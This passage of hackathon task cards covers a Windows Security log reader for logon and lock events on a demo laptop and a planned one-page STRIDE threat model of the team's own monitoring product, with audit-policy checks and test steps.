- [ ] `pytest` (whole repo) passes.
- [ ] HUMAN step below observed, at least for 4624/4625; 4800/4801 only if the audit policy allows it (stretch inside a stretch).

### How to test without hardware
Fake `reader` function (above).

### HUMAN steps (if any)
On DESK-01, elevated PowerShell:
1. Check audit policy first: `auditpol /get /subcategory:"Logon"` and `auditpol /get /subcategory:"Other Logon/Logoff Events"`. If "Other Logon/Logoff Events" shows "No Auditing", 4800/4801 will never appear: enable it with `auditpol /set /subcategory:"Other Logon/Logoff Events" /success:enable /failure:enable` if the team agrees to change audit policy on the demo laptop (note it as a change made for the demo).
2. Set `windows_security_log: true` in `agent.yaml`, start the agent.
3. Lock (`Win+L`) / unlock the machine; `Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4800,4801} -MaxEvents 5 | Select Id,TimeCreated` to confirm the events exist, then check the backend received the confirmation events (if the audit policy was enabled).
4. From another machine on the LAN, RDP into DESK-01 (or simulate with `Invoke-Command`/a local `runas` producing logon type 2) while the desk is empty. Expected: `auth.attempt {password_ok:true, kind:"windows", event_id:4624, logon_type:10}` with the RDP title on the Logs vs Body tab, then within ~2.5 s `alert.login_no_body` and `response.lock` for DESK-01.

### Out of scope
Denying a Windows logon before it happens (the agent only reads the log after the fact; containment by lock is the response).

### Gotchas
- Event IDs and their property layout vary across Windows 10/11 builds: verify the `Message` text format on the actual DESK-01 build before trusting a parse.
- Needs elevation; without it, `Get-WinEvent` on the Security log returns an access-denied error — handle it as "no new events" rather than crashing.
- 4800/4801 are often NOT audited by default: say so plainly if it does not show up ("stretch, only if the audit policy allows it", role C's own words).

### If blocked
If the audit policy cannot be changed on the demo laptop, ship only 4624/4625 handling and report 4800/4801 as not available.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "Windows Security log reader (4624/4625, best-effort 4800/4801) + LoginVsBodyRule on windows logons", "check the grace/cooldown path and the RDP explanation".

---

## C6.4 · Threat model of our own product (STRIDE)
**Role:** C (Cyber/endpoint) · **Priority:** stretch · **Size:** M · **Milestone:** SUN10 · **Hardware:** no
**Depends on:** C6.3 · **Blocks:** none
**Covers (old IDs):** C6.4
**Read first:** contract §17, §18; role C C6.4

### Goal
A one-page STRIDE-style threat model of Body-vs-Logs itself (not the thing it protects), listing the attacks from role C's own hint list and which mitigations already exist vs. are missing.

### Files
- Create: `docs/threat-model.md`
- Modify: none
- Do NOT touch: any code

### Interface (exact)
`docs/threat-model.md` structure: one table, columns `STRIDE category | Threat | Target component | Mitigation today | Gap / production fix`. Minimum rows (from role C's own list plus the obvious extras):
1. **Spoofing** — a fake desk agent connects to `/ws/agent` claiming to be `DESK-01` → mitigated today by the `BVL_TOKEN` bearer check (contract §17); gap: the same token is shared by all agents/clients, no per-host credential.
2. **Spoofing** — fake sensor serial lines injected into the ingest pipeline (not over the authenticated API) → mitigation today: minimal (A's ingest trusts the COM port it was told to read); gap: no signing of serial lines; production fix: per-node signed packets or a trusted USB hub allowlist.
3. **Tampering** — replayed/old events re-submitted to `POST /api/events` to fake a body being present → mitigation: backend sets `ts` itself (contract §11.1: never trusts producer time) which limits but does not fully stop replay of a *current* fabricated event; gap: no event signing or nonce; production fix: per-producer signing keys + nonce/sequence check.
4. **Repudiation** — an alert or command is disputed after the fact → mitigation: append-only JSONL recorder (B1.8); gap: no hash chain in the base build (B1.8 lists it as stretch); production fix: the hash-chained recorder, `GET /api/audit/verify`.
5. **Information disclosure** — the dashboard token injection (`window.BVL_TOKEN`) is visible to anyone who can view page source → mitigation: demo-only LAN, not internet-exposed; gap: no per-viewer auth; production fix: short-lived session tokens, TLS.
6. **Denial of service** — an attacker triggers `isolate` repeatedly (if they could reach the API) to strand a laptop, or floods `/api/auth/check` to exhaust the 300 ms rule-engine budget → mitigation: bearer token on every write endpoint, engine timeout + fail-closed; gap: no rate limiting on the backend API itself (only the portal has one, C2.6); production fix: API-level rate limiting / WAF.
7. **Denial of service** — an attacker spams the agent's `/ws/agent` reconnect to exhaust backend resources → mitigation: one connection per host is expected; gap: no explicit connection cap; production fix: per-host connection limit in `AgentHub`.
8. **Elevation of privilege** — a non-admin process on DESK-01 asks the agent (which IS elevated) to run an arbitrary command → mitigation: the agent's command set is a fixed small list (`lock`/`isolate`/`release`/`suspend`/`resume`/module commands), no shell/arbitrary-exec command exists; gap: the agent itself, once compromised, has full elevated power (C6.3 "agent tamper-resistance"); production fix: code signing + integrity monitoring of the agent process.
9. **Tampering** — someone edits `config/rules.yaml` / `config/portal_users.yaml` on the SOC laptop directly → mitigation: filesystem permissions of the OS account running the backend; gap: no in-app integrity check of config files; production fix: config signing or a read-only deployment artifact.
Each row: 1-2 sentences in "Mitigation today" and "Gap / production fix". No row may claim a mitigation that is not actually implemented by a merged card (cross-check against C1.5, C2.2, B1.6, B1.8).

### Steps
1. Write the table (at least the 9 rows above; add more only if the team raises them).
2. Cross-check "Mitigation today" against the actually-merged code (C6.1's findings, B1.6, B1.8) before publishing; mark anything uncertain as "TODO verify" rather than guessing.
3. Link it from `docs/pitch-limits.md` (C6.3) with one line: "full threat model: docs/threat-model.md".

### Acceptance criteria (all must pass)
- [ ] File exists with the 9-row table at minimum.
- [ ] Every "Mitigation today" cell is checked against a real merged card/file (list which card in a short footnote or parenthetical).
- [ ] `docs/pitch-limits.md` links to it.

### How to test without hardware
Documentation review; no code.

### HUMAN steps (if any)
none

### Out of scope
Fixing any of the gaps (future work, not this hackathon). D's threat surface (badges/radio) — mention only if trivial, not required.

### Gotchas
- Keep it to one page; judges skim, they do not read a security whitepaper during a demo.
- Do not invent mitigations that are not in the actual code.

### If blocked
none.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "STRIDE threat model, 9 rows", "cross-checked against merged code".
